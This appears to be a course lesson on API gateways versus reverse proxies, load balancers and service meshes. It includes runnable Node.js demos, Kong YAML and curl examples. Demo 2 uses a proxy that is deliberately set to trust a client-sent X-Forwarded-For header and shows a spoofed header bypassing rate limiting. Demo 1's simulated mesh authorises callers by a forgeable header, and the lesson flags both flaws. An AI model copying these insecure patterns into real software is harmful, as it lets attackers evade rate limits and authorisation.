<p><strong>Why Service Mesh does NOT replace API Gateway (and when to stay away from it):</strong> Istio and Linkerd excel at East–West reliability and zero-trust mTLS between your own services, but they are not built to manage external API consumers, API key onboarding, commercial quota plans, or BFF transformations. In large companies, <strong>API Gateway guards the outer North–South edge and hands traffic into the Service Mesh inside</strong>. Just as importantly: <strong>do NOT add Istio or Linkerd to a 3-service student project or a small startup VPS.</strong> Every Pod gains an extra proxy container consuming CPU and RAM, TLS/policy misconfigurations become much harder to debug, and your team spends weeks learning mesh YAML instead of shipping features. Architectural trade-offs of service meshes will be covered in depth in <a href="/courses/software-architecture/learn?lessonSlug=swarch-10-2-gateway-bff">Software Architecture 10.2</a> and resilience patterns in <a href="/courses/distributed-systems">Distributed Systems</a>.</p>

<h3>Run it step by step: watch all four layers work — and see plain proxy vs API Gateway</h3>
<p>Let us move from diagrams to live packets on <code>127.0.0.1</code>. Remember our two clear layers: first, <strong>two self-contained Node.js 22+ scripts that actually run</strong> and produce verified output; second, the <strong>equivalent Kong OSS <code>kong:3.9</code> declarative YAML</strong> (not executed on this machine — ready for you to run with Docker on your laptop).</p>

<p><strong>Demo 1 — All four roles on one live request map:</strong> in <code>chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</code>, we spin up a mini Edge Reverse Proxy (<code>21420</code>), an API Gateway (<code>21422</code>), a Rooms Load Balancer (<code>21423</code>) sitting in front of two identical replicas (<code>rooms-1</code> on <code>21424</code>, <code>rooms-2</code> on <code>21425</code>), plus a simulated Service Mesh sidecar pair (<code>21427</code> ↔ <code>21428</code>) guarding East–West calls from <code>bookings-service</code> (<code>21426</code>) to <code>rooms-service</code>. Save and run:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</span>
import http from 'node:http';

const PORT_EDGE_PROXY = 21420;
const PORT_WEB = 21421;
const PORT_GATEWAY = 21422;
const PORT_ROOMS_LB = 21423;
const PORT_ROOMS_1 = 21424;
const PORT_ROOMS_2 = 21425;
const PORT_BOOKINGS = 21426;
const PORT_BOOKINGS_SIDECAR_OUT = 21427;
const PORT_ROOMS_SIDECAR_IN = 21428;

const API_KEYS = new Map([
  ['key-mobile-01', { consumer: 'labflow-mobile' }],
]);
const ALLOWED_MESH_CALLERS = new Set([
  'spiffe://labflow.internal/ns/prod/sa/bookings',
]);

let lbCalls = 0;
let lbCursor = 0;
let meshTransientFaultLeft = 1;

<span class="tok-comment">// 1. Web frontend (static/SSR app, not an API)</span>
const webApp = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    layer: 'web-frontend',
    path: req.url,
    forwardedProto: req.headers['x-forwarded-proto'],
  }));
});

<span class="tok-comment">// 2. Two identical replicas of rooms-service (rooms-1 and rooms-2)</span>
const makeRoomsReplica = (replicaName) =&gt;
  http.createServer((req, res) =&gt; {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      service: 'rooms-service',
      replica: replicaName,
      path: req.url,
      consumer: req.headers['x-consumer-id'] ?? 'internal-mesh',
      meshCaller: req.headers['x-mesh-spiffe'] ?? null,
      available: true,
    }));
  });

const rooms1 = makeRoomsReplica('rooms-1');
const rooms2 = makeRoomsReplica('rooms-2');

<span class="tok-comment">// 3. Load Balancer spreading traffic across identical rooms-service replicas</span>
const roomsReplicas = [
  &#96;http://127.0.0.1:&#36;{PORT_ROOMS_1}&#96;,
  &#96;http://127.0.0.1:&#36;{PORT_ROOMS_2}&#96;,
];
const roomsLB = http.createServer(async (req, res) =&gt; {
  lbCalls++;
  for (let attempt = 0; attempt &lt; roomsReplicas.length; attempt++) {
    const idx = lbCursor % roomsReplicas.length;
    lbCursor++;
    const target = roomsReplicas[idx];
    try {
      const upstream = await fetch(&#96;&#36;{target}&#36;{req.url}&#96;, {
        headers: {
          'x-consumer-id': String(req.headers['x-consumer-id'] ?? ''),
        },
      });
      res.writeHead(upstream.status, {
        'Content-Type': 'application/json',
        'X-LB-Target': target,
      });
      res.end(await upstream.text());
      return;
    } catch {
      <span class="tok-comment">// This replica died -&gt; LB automatically fails over to the next replica</span>
    }
  }
  res.writeHead(503, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ error: 'All rooms replicas down' }));
});

<span class="tok-comment">// 4. Simulated Service Mesh (East-West): NO real mTLS here — uses an x-mesh-spiffe header</span>
<span class="tok-comment">//    only to illustrate retries + authz rules (real meshes derive identity from TLS certs)</span>
const roomsInboundSidecar = http.createServer(async (req, res) =&gt; {
  const caller = req.headers['x-mesh-spiffe'];
  if (typeof caller !== 'string' || !ALLOWED_MESH_CALLERS.has(caller)) {
    res.writeHead(403, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Mesh authz policy denied (simulated SPIFFE header): untrusted internal caller' }));
    return;
  }
  if (meshTransientFaultLeft &gt; 0) {
    meshTransientFaultLeft--;
    res.writeHead(503, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Transient pod restart 503' }));
    return;
  }
  const upstream = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ROOMS_1}&#36;{req.url}&#96;, {
    headers: { 'x-mesh-spiffe': caller },
  });
  res.writeHead(upstream.status, { 'Content-Type': 'application/json' });
  res.end(await upstream.text());
});

const bookingsOutboundSidecar = http.createServer(async (req, res) =&gt; {
  const spiffe = 'spiffe://labflow.internal/ns/prod/sa/bookings';
  let attempts = 0;
  let lastRes;
  while (attempts &lt; 2) {
    attempts++;
    lastRes = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ROOMS_SIDECAR_IN}&#36;{req.url}&#96;, {
      headers: { 'x-mesh-spiffe': spiffe },
    });
    if (lastRes.status !== 503) break;
  }
  res.writeHead(lastRes.status, {
    'Content-Type': 'application/json',
    'X-Mesh-Retries': String(attempts - 1),
  });
  res.end(await lastRes.text());
});

<span class="tok-comment">// 5. bookings-service (calls local sidecar; zero retry or mTLS code in app)</span>
const bookingsService = http.createServer(async (req, res) =&gt; {
  const check = await fetch(&#96;http://127.0.0.1:&#36;{PORT_BOOKINGS_SIDECAR_OUT}/check?room=Lab-A101&#96;);
  const checkBody = await check.json();
  res.writeHead(201, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'bookings-service',
    bookedBy: req.headers['x-consumer-id'],
    eastWestCheck: {
      status: check.status,
      meshRetries: Number(check.headers.get('x-mesh-retries') ?? 0),
      simulatedCaller: checkBody.meshCaller,
      answeredByReplica: checkBody.replica,
    },
  }));
});

<span class="tok-comment">// 6. API Gateway (North-South): check API key, strip /api, route across services</span>
let reqSeq = 0;
const apiGateway = http.createServer(async (req, res) =&gt; {
  const reqId = &#96;gw-&#36;{String(++reqSeq).padStart(2, '0')}&#96;;
  const key = req.headers['x-api-key'];
  const auth = typeof key === 'string' ? API_KEYS.get(key) : null;
  if (!auth) {
    res.writeHead(401, { 'Content-Type': 'application/json', 'X-Request-Id': reqId });
    res.end(JSON.stringify({ error: 'Unauthorized at API Gateway' }));
    return;
  }
  const urlPath = req.url ?? '/';
  let targetUrl = null;
  if (urlPath.startsWith('/api/rooms')) {
    const rest = urlPath.slice('/api/rooms'.length) || '/';
    targetUrl = &#96;http://127.0.0.1:&#36;{PORT_ROOMS_LB}&#36;{rest}&#96;;
  } else if (urlPath.startsWith('/api/bookings')) {
    const rest = urlPath.slice('/api/bookings'.length) || '/';
    targetUrl = &#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}&#36;{rest}&#96;;
  }
  if (!targetUrl) {
    res.writeHead(404, { 'Content-Type': 'application/json', 'X-Request-Id': reqId });
    res.end(JSON.stringify({ error: 'Unknown API route' }));
    return;
  }
  const upstream = await fetch(targetUrl, {
    method: req.method,
    headers: { 'x-consumer-id': auth.consumer, 'x-request-id': reqId },
  });
  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Request-Id': reqId,
    'X-Handled-By': 'api-gateway',
  });
  res.end(await upstream.text());
});

<span class="tok-comment">// 7. Edge Reverse Proxy (like edge Nginx): split /web vs /api, add X-Forwarded-*</span>
const edgeProxy = http.createServer(async (req, res) =&gt; {
  const urlPath = req.url ?? '/';
  const isApi = urlPath.startsWith('/api/');
  const target = isApi
    ? &#96;http://127.0.0.1:&#36;{PORT_GATEWAY}&#36;{urlPath}&#96;
    : &#96;http://127.0.0.1:&#36;{PORT_WEB}&#36;{urlPath}&#96;;
  const headers = {
    'x-forwarded-proto': 'https',
    'x-forwarded-for': '203.0.113.42',
  };
  if (req.headers['x-api-key']) headers['x-api-key'] = String(req.headers['x-api-key']);
  const upstream = await fetch(target, { method: req.method, headers });
  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Edge-Proxy': 'nginx-sim',
  });
  res.end(await upstream.text());
});

const listen = (s, p) =&gt; new Promise((ok) =&gt; s.listen(p, '127.0.0.1', ok));
const close = (s) =&gt; new Promise((ok) =&gt; (s.listening ? s.close(ok) : ok()));
const guard = setTimeout(() =&gt; process.exit(1), 15_000);
guard.unref();

const allServers = [
  webApp, rooms1, rooms2, roomsLB,
  roomsInboundSidecar, bookingsOutboundSidecar, bookingsService,
  apiGateway, edgeProxy,
];

try {
  await Promise.all([
    listen(webApp, PORT_WEB),
    listen(rooms1, PORT_ROOMS_1),
    listen(rooms2, PORT_ROOMS_2),
    listen(roomsLB, PORT_ROOMS_LB),
    listen(roomsInboundSidecar, PORT_ROOMS_SIDECAR_IN),
    listen(bookingsOutboundSidecar, PORT_BOOKINGS_SIDECAR_OUT),
    listen(bookingsService, PORT_BOOKINGS),
    listen(apiGateway, PORT_GATEWAY),
    listen(edgeProxy, PORT_EDGE_PROXY),
  ]);

  const r1 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/web/home&#96;);
  console.log(&#96;1. [Reverse Proxy] GET /web/home =&gt; HTTP &#36;{r1.status} &#36;{await r1.text()}&#96;);

  const r2 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/rooms/list&#96;, {
    headers: { 'x-api-key': 'key-mobile-01' },
  });
  const r3 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/rooms/list&#96;, {
    headers: { 'x-api-key': 'key-mobile-01' },
  });
  console.log(&#96;2. [GW + LB #1]    GET /api/rooms/list =&gt; HTTP &#36;{r2.status} &#36;{await r2.text()}&#96;);
  console.log(&#96;3. [GW + LB #2]    GET /api/rooms/list =&gt; HTTP &#36;{r3.status} &#36;{await r3.text()}&#96;);

  const lbBefore = lbCalls;
  const r4 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/rooms/list&#96;);
  console.log(&#96;4. [GW Block]      Khong key =&gt; HTTP &#36;{r4.status} &#36;{await r4.text()} (lbCalls: &#36;{lbBefore} -&gt; &#36;{lbCalls})&#96;);

  await close(rooms2);
  const r5 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/rooms/list&#96;, {
    headers: { 'x-api-key': 'key-mobile-01' },
  });
  const r6 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/rooms/list&#96;, {
    headers: { 'x-api-key': 'key-mobile-01' },
  });
  console.log(&#96;5. [LB Failover 1] rooms-2 da tat =&gt; HTTP &#36;{r5.status} &#36;{await r5.text()}&#96;);
  console.log(&#96;6. [LB Failover 2] rooms-2 da tat =&gt; HTTP &#36;{r6.status} &#36;{await r6.text()}&#96;);

  const r7 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/bookings/create&#96;, {
    method: 'POST',
    headers: { 'x-api-key': 'key-mobile-01' },
  });
  console.log(&#96;7. [Service Mesh]  POST /api/bookings/create =&gt; HTTP &#36;{r7.status} &#36;{await r7.text()}&#96;);

  const r8 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ROOMS_SIDECAR_IN}/check?room=Lab-A101&#96;, {
    headers: { 'x-mesh-spiffe': 'spiffe://labflow.internal/ns/dev/sa/unknown-pod' },
  });
  console.log(&#96;8. [Mesh Authz Sim] Pod khong hop le goi rooms-sidecar =&gt; HTTP &#36;{r8.status} &#36;{await r8.text()}&#96;);
} finally {
  clearTimeout(guard);
  await Promise.all(allServers.map(close));
}</code></pre>

<pre><code class="language-bash">node chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</code></pre>
<div class="out">1. [Reverse Proxy] GET /web/home =&gt; HTTP 200 {"layer":"web-frontend","path":"/web/home","forwardedProto":"https"}
2. [GW + LB #1]    GET /api/rooms/list =&gt; HTTP 200 {"service":"rooms-service","replica":"rooms-1","path":"/list","consumer":"labflow-mobile","meshCaller":null,"available":true}
3. [GW + LB #2]    GET /api/rooms/list =&gt; HTTP 200 {"service":"rooms-service","replica":"rooms-2","path":"/list","consumer":"labflow-mobile","meshCaller":null,"available":true}
4. [GW Block]      Khong key =&gt; HTTP 401 {"error":"Unauthorized at API Gateway"} (lbCalls: 2 -&gt; 2)
5. [LB Failover 1] rooms-2 da tat =&gt; HTTP 200 {"service":"rooms-service","replica":"rooms-1","path":"/list","consumer":"labflow-mobile","meshCaller":null,"available":true}
6. [LB Failover 2] rooms-2 da tat =&gt; HTTP 200 {"service":"rooms-service","replica":"rooms-1","path":"/list","consumer":"labflow-mobile","meshCaller":null,"available":true}
7. [Service Mesh]  POST /api/bookings/create =&gt; HTTP 201 {"service":"bookings-service","bookedBy":"labflow-mobile","eastWestCheck":{"status":200,"meshRetries":1,"simulatedCaller":"spiffe://labflow.internal/ns/prod/sa/bookings","answeredByReplica":"rooms-1"}}
8. [Mesh Authz Sim] Pod khong hop le goi rooms-sidecar =&gt; HTTP 403 {"error":"Mesh authz policy denied (simulated SPIFFE header): untrusted internal caller"}</div>

<p><em>(Real single run measured on the authoring machine: macOS arm64, Node v22.23.3 — you will see the same logical flow on your machine.)</em> Read every line of that output — all four boundaries are right in front of your eyes:</p>
<ul>
  <li><strong>Line 1 (Reverse Proxy):</strong> <code>/web/home</code> goes straight to <code>web-frontend</code> with <code>forwardedProto: "https"</code>; it never touches API auth.</li>
  <li><strong>Lines 2–3 (API Gateway + Load Balancer):</strong> Gateway authenticates <code>key-mobile-01</code> as <code>labflow-mobile</code> and strips <code>/api/rooms</code> to <code>/list</code>; then the Load Balancer alternates between identical replicas <code>rooms-1</code> and <code>rooms-2</code>.</li>
  <li><strong>Line 4 (Gateway blocks early):</strong> Missing key returns <code>401</code> right at the API Gateway — notice <code>lbCalls: 2 -&gt; 2</code>, proving neither the Load Balancer nor the backend wasted a single CPU cycle.</li>
  <li><strong>Lines 5–6 (Load Balancer failover):</strong> After shutting down <code>rooms-2</code>, the Load Balancer silently routes both calls to healthy <code>rooms-1</code> with zero client errors.</li>
  <li><strong>Lines 7–8 (Simulated Service Mesh East–West):</strong> When <code>bookings-service</code> calls <code>rooms-service</code> internally, its outbound sidecar automatically retries a simulated transient <code>503</code> (<code>meshRetries: 1</code>) so the booking still succeeds with <code>201</code>; meanwhile, Line 8 simulates an unauthorized pod hitting the inbound sidecar and getting <code>403</code>.</li>
</ul>

<div class="callout warn"><p><strong>Important clarification on Lines 7–8 — this demo does NOT run real mTLS:</strong> in the Node.js script above, <code>x-mesh-spiffe</code> is just a plain HTTP header that anyone could forge by hand (in fact, Line 8 literally types that header manually!). It only stands in as a placeholder to show the retry and authorization flow without generating X.509 certificates. In a <strong>real Service Mesh</strong> (Istio / Linkerd), two distinct mechanisms make this secure: (1) the proxy extracts the caller&#39;s SPIFFE identity from a short-lived cryptographic certificate during the <strong>mutual TLS (mTLS) handshake</strong> — it never trusts a client-sent HTTP header; and (2) mTLS alone only proves identity — actually blocking an unauthorized pod with <strong><code>403 Forbidden</code></strong> requires declaring an explicit <strong>authorization policy</strong> (such as an Istio <code>AuthorizationPolicy</code>) allowing only <code>bookings</code> to call <code>rooms</code>.</p></div>

<p><strong>Demo 2 — Shared NAT IP limits and a misconfigured <code>X-Forwarded-For</code> proxy vs API Gateway:</strong> picture a realistic university campus or corporate office where <code>partner-free</code> and paying customer <code>partner-pro</code> both egress through the exact same NAT IP <code>203.0.113.10</code>. Run <code>chay/api-gateway-0-1-so-sanh/02-nginx-limit-vs-gateway.mjs</code> to see two separate issues side by side: (1) why flat per-IP throttling punishes paying users behind shared NAT, and (2) what happens when a proxy is <strong>misconfigured</strong> to blindly trust <code>X-Forwarded-For</code> from every client (like setting <code>set_real_ip_from 0.0.0.0/0; real_ip_header X-Forwarded-For;</code> in Nginx):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-1-so-sanh/02-nginx-limit-vs-gateway.mjs</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-1-so-sanh/02-nginx-limit-vs-gateway.mjs</span>
import http from 'node:http';

const PORT_PLAIN_PROXY = 21430;
const PORT_API_GATEWAY = 21431;
const PORT_CATALOG = 21432;

const CONSUMERS = new Map([
  ['key-free-01', { consumer: 'partner-free', limit: 2 }],
  ['key-pro-99', { consumer: 'partner-pro', limit: 5 }],
]);

const catalogService = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ ok: true, items: ['Oscilloscope', 'ESP32-Kit'] }));
});

<span class="tok-comment">// 1. Misconfigured IP proxy: counts by IP AND blindly trusts X-Forwarded-For from any client</span>
<span class="tok-comment">//    (like Nginx set_real_ip_from 0.0.0.0/0; real_ip_header X-Forwarded-For; — default nginx.conf with $binary_remote_addr is NOT spoofable this way)</span>
const ipCounters = new Map();
const plainProxy = http.createServer(async (req, res) =&gt; {
  const clientIp = String(req.headers['x-forwarded-for'] ?? req.socket.remoteAddress).split(',')[0].trim();
  const count = (ipCounters.get(clientIp) ?? 0) + 1;
  ipCounters.set(clientIp, count);

  if (count &gt; 2) {
    res.writeHead(429, { 'Content-Type': 'application/json', 'Retry-After': '60' });
    res.end(JSON.stringify({ error: &#96;IP &#36;{clientIp} exceeded flat proxy limit (2/min)&#96; }));
    return;
  }
  const upstream = await fetch(&#96;http://127.0.0.1:&#36;{PORT_CATALOG}&#36;{req.url}&#96;);
  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Proxy-Limit-Key': &#96;ip:&#36;{clientIp}&#96;,
  });
  res.end(await upstream.text());
});

<span class="tok-comment">// 2. API Gateway: counts by verified consumer from API key (ignores spoofed IP headers)</span>
const consumerCounters = new Map();
const apiGateway = http.createServer(async (req, res) =&gt; {
  const key = req.headers['x-api-key'];
  const auth = typeof key === 'string' ? CONSUMERS.get(key) : null;
  if (!auth) {
    res.writeHead(401, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Missing or invalid API key' }));
    return;
  }
  const count = (consumerCounters.get(auth.consumer) ?? 0) + 1;
  consumerCounters.set(auth.consumer, count);

  if (count &gt; auth.limit) {
    res.writeHead(429, {
      'Content-Type': 'application/json',
      'Retry-After': '60',
      'RateLimit-Limit': String(auth.limit),
      'RateLimit-Remaining': '0',
    });
    res.end(JSON.stringify({ error: &#96;Consumer &#36;{auth.consumer} hit plan quota (&#36;{auth.limit}/min)&#96; }));
    return;
  }
  const upstream = await fetch(&#96;http://127.0.0.1:&#36;{PORT_CATALOG}&#36;{req.url}&#96;);
  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Consumer-Id': auth.consumer,
    'RateLimit-Limit': String(auth.limit),
    'RateLimit-Remaining': String(auth.limit - count),
  });
  res.end(await upstream.text());
});

const listen = (s, p) =&gt; new Promise((ok) =&gt; s.listen(p, '127.0.0.1', ok));
const close = (s) =&gt; new Promise((ok) =&gt; (s.listening ? s.close(ok) : ok()));
const guard = setTimeout(() =&gt; process.exit(1), 15_000);
guard.unref();

try {
  await Promise.all([
    listen(catalogService, PORT_CATALOG),
    listen(plainProxy, PORT_PLAIN_PROXY),
    listen(apiGateway, PORT_API_GATEWAY),
  ]);

  console.log('=== A. Proxy gioi han theo IP &amp; cau hinh SAI tin X-Forwarded-For (2 req/min, cung NAT 203.0.113.10) ===');
  for (let i = 1; i &lt;= 2; i++) {
    const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PLAIN_PROXY}/devices&#96;, {
      headers: { 'x-forwarded-for': '203.0.113.10', 'x-api-key': 'key-free-01' },
    });
    console.log(&#96;partner-free #&#36;{i} =&gt; HTTP &#36;{r.status} (limitKey=&#36;{r.headers.get('x-proxy-limit-key')})&#96;);
  }
  const proBlocked = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PLAIN_PROXY}/devices&#96;, {
    headers: { 'x-forwarded-for': '203.0.113.10', 'x-api-key': 'key-pro-99' },
  });
  console.log(&#96;partner-pro  #1 (cung IP NAT!) =&gt; HTTP &#36;{proBlocked.status} &#36;{await proBlocked.text()}&#96;);

  const spoofBypass = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PLAIN_PROXY}/devices&#96;, {
    headers: { 'x-forwarded-for': '198.51.100.77', 'x-api-key': 'key-free-01' },
  });
  console.log(&#96;Ke xau gia X-Forwarded-For: 198.51.100.77 =&gt; HTTP &#36;{spoofBypass.status} (vuot rao thanh cong!)&#96;);

  console.log('&#92;n=== B. API Gateway (gioi han theo consumer: free=2/min, pro=5/min) ===');
  for (let i = 1; i &lt;= 3; i++) {
    const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_API_GATEWAY}/devices&#96;, {
      headers: { 'x-forwarded-for': '203.0.113.10', 'x-api-key': 'key-free-01' },
    });
    console.log(&#96;partner-free #&#36;{i} =&gt; HTTP &#36;{r.status} remaining=&#36;{r.headers.get('ratelimit-remaining')} &#36;{r.status === 429 ? await r.text() : ''}&#96;.trim());
  }
  for (let i = 1; i &lt;= 2; i++) {
    const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_API_GATEWAY}/devices&#96;, {
      headers: { 'x-forwarded-for': '203.0.113.10', 'x-api-key': 'key-pro-99' },
    });
    console.log(&#96;partner-pro  #&#36;{i} (cung IP NAT!) =&gt; HTTP &#36;{r.status} remaining=&#36;{r.headers.get('ratelimit-remaining')}&#96;);
  }
  const spoofBlocked = await fetch(&#96;http://127.0.0.1:&#36;{PORT_API_GATEWAY}/devices&#96;, {
    headers: { 'x-forwarded-for': '198.51.100.77', 'x-api-key': 'key-free-01' },
  });
  console.log(&#96;Ke xau gia X-Forwarded-For: 198.51.100.77 =&gt; HTTP &#36;{spoofBlocked.status} &#36;{await spoofBlocked.text()}&#96;);
} finally {
  clearTimeout(guard);
  await Promise.all([close(apiGateway), close(plainProxy), close(catalogService)]);
}</code></pre>

<pre><code class="language-bash">node chay/api-gateway-0-1-so-sanh/02-nginx-limit-vs-gateway.mjs</code></pre>
<div class="out">=== A. Proxy gioi han theo IP &amp; cau hinh SAI tin X-Forwarded-For (2 req/min, cung NAT 203.0.113.10) ===
partner-free #1 =&gt; HTTP 200 (limitKey=ip:203.0.113.10)
partner-free #2 =&gt; HTTP 200 (limitKey=ip:203.0.113.10)
partner-pro  #1 (cung IP NAT!) =&gt; HTTP 429 {"error":"IP 203.0.113.10 exceeded flat proxy limit (2/min)"}
Ke xau gia X-Forwarded-For: 198.51.100.77 =&gt; HTTP 200 (vuot rao thanh cong!)

=== B. API Gateway (gioi han theo consumer: free=2/min, pro=5/min) ===
partner-free #1 =&gt; HTTP 200 remaining=1
partner-free #2 =&gt; HTTP 200 remaining=0
partner-free #3 =&gt; HTTP 429 remaining=0 {"error":"Consumer partner-free hit plan quota (2/min)"}
partner-pro  #1 (cung IP NAT!) =&gt; HTTP 200 remaining=4
partner-pro  #2 (cung IP NAT!) =&gt; HTTP 200 remaining=3
Ke xau gia X-Forwarded-For: 198.51.100.77 =&gt; HTTP 429 {"error":"Consumer partner-free hit plan quota (2/min)"}</div>

<p>Notice the exact distinction in Part A: the <code>X-Forwarded-For</code> bypass happens <em>only</em> because <code>plainProxy</code> simulates a <strong>misconfigured</strong> proxy that blindly trusts <code>X-Forwarded-For</code> sent by any client (equivalent to <code>set_real_ip_from 0.0.0.0/0; real_ip_header X-Forwarded-For;</code> in Nginx — remember that Nginx&#39;s <code>real_ip_header</code> defaults to <code>X-Real-IP</code>, so both directives together are what make Nginx read <code>X-Forwarded-For</code>). The default <code>nginx.conf</code> shown earlier uses <code>&#36;binary_remote_addr</code> (the real TCP peer IP) and is <strong>not</strong> vulnerable to <code>X-Forwarded-For</code> spoofing — though pure per-IP throttling still blocks <code>partner-pro</code> whenever <code>partner-free</code> uses up the shared NAT IP quota.</p>

<p><strong>Layer 2 — The equivalent Kong OSS <code>kong:3.9</code> declarative YAML (DB-less mode):</strong> in real life, Kong combines three of those layers cleanly in one declarative file — it acts as your reverse proxy, load-balances identical targets inside an <code>upstream</code>, and enforces per-consumer <code>key-auth</code> and <code>rate-limiting</code> (using <code>policy: local</code> in single-node DB-less mode; multi-node Redis counting comes in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-3-2-redis-cum">Lesson 3.2</a>). Note that official docs at <code>developer.konghq.com</code> cover newer licensed releases (up to 3.17), so stick to the open-source plugins below when running <code>kong:3.9</code>.</p>

<p><strong>Important prerequisite before calling Kong:</strong> Demo 1 shuts down all its HTTP servers as soon as it finishes. If you point Kong&#39;s <code>rooms-upstream</code> at ports <code>21424</code> and <code>21425</code> without starting long-running backends first, every <code>curl</code> call will return <code>502 Bad Gateway</code> or <code>503 Service Unavailable</code> instead of <code>200</code>. Start the persistent two-replica backend script <code>chay/api-gateway-0-1-so-sanh/03-rooms-backends.mjs</code> in a separate terminal first and leave it running:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-1-so-sanh/03-rooms-backends.mjs</span>
<span class="tok-comment">// Keeps rooms-1 (21424) and rooms-2 (21425) running for Kong kong.yml</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-1-so-sanh/03-rooms-backends.mjs</span>
import http from 'node:http';

const HOST = process.env.HOST ?? '0.0.0.0';
const PORTS = [
  ['rooms-1', 21424],
  ['rooms-2', 21425],
];

const servers = PORTS.map(([replica, port]) =&gt; {
  const server = http.createServer((req, res) =&gt; {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      service: 'rooms-service',
      replica,
      path: req.url,
      consumer: req.headers['x-consumer-username'] ?? req.headers['x-consumer-id'] ?? null,
      available: true,
    }));
  });
  server.listen(port, HOST, () =&gt; {
    console.log(&#96;&#36;{replica} listening on http://&#36;{HOST}:&#36;{port}&#96;);
  });
  return server;
});

const shutdown = () =&gt; {
  for (const s of servers) s.close();
};
process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);</code></pre>

<div class="callout warn"><p><strong>Linux Docker note for <code>host.docker.internal</code>:</strong> Docker Desktop on macOS and Windows maps <code>host.docker.internal</code> automatically, whereas Docker Engine on Linux does not. On Linux, add <code>extra_hosts: ["host.docker.internal:host-gateway"]</code> to your Kong service in <code>docker-compose.yml</code> (or pass <code>--add-host=host.docker.internal:host-gateway</code> to <code>docker run</code>), AND make sure the host backends listen on an address reachable from the Docker bridge (such as <code>0.0.0.0</code>, not only <code>127.0.0.1</code> — which is why <code>03-rooms-backends.mjs</code> binds <code>0.0.0.0</code> by default).</p></div>

<p><em>(The Kong YAML and <code>curl</code> commands below are NOT run on the authoring machine — they require Docker and Kong 3.9 on your computer; the equivalent behavior ran in Demos 1 and 2 above.)</em></p>

<pre><code class="language-yaml"><span class="tok-comment"># kong.yml — Kong OSS 3.9 DB-less: Reverse Proxy + Upstream Load Balancer + Consumer Quotas</span>
<span class="tok-comment"># (not run on the authoring machine — requires Docker; equivalent behavior ran in Demos 1 &amp; 2)</span>
_format_version: "3.0"

upstreams:
  - name: rooms-upstream
    targets:
      - target: host.docker.internal:21424
        weight: 100
      - target: host.docker.internal:21425
        weight: 100

services:
  - name: rooms-service
    host: rooms-upstream
    routes:
      - name: rooms-route
        paths:
          - /api/rooms
        strip_path: true
    plugins:
      - name: key-auth

consumers:
  - username: partner-free
    keyauth_credentials:
      - key: key-free-01
    plugins:
      - name: rate-limiting
        config:
          minute: 2
          policy: local
  - username: partner-pro
    keyauth_credentials:
      - key: key-pro-99
    plugins:
      - name: rate-limiting
        config:
          minute: 5
          policy: local</code></pre>

<pre><code class="language-bash"><span class="tok-comment"># Terminal 1: start the persistent rooms-1 (21424) &amp; rooms-2 (21425) backends first</span>
node chay/api-gateway-0-1-so-sanh/03-rooms-backends.mjs

<span class="tok-comment"># Terminal 2: after starting kong:3.9 on proxy port 8000 (setup in Lesson 0.2):</span>
<span class="tok-comment"># 1. Missing API key -&gt; HTTP 401 from Kong before touching rooms-upstream</span>
curl -i http://127.0.0.1:8000/api/rooms/list

<span class="tok-comment"># 2. partner-free calls 3 times -&gt; calls 1 &amp; 2 return HTTP 200; call 3 returns HTTP 429</span>
<span class="tok-comment">#    with RateLimit-Limit: 2, RateLimit-Remaining: 0 and Retry-After</span>
KEY_FREE_01=key-free-01
curl -i -H "apikey: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/rooms/list

<span class="tok-comment"># 3. partner-pro from the exact same IP still returns HTTP 200 with RateLimit-Limit: 5</span>
KEY_PRO_99=key-pro-99
curl -i -H "apikey: &#36;KEY_PRO_99" http://127.0.0.1:8000/api/rooms/list</code></pre>

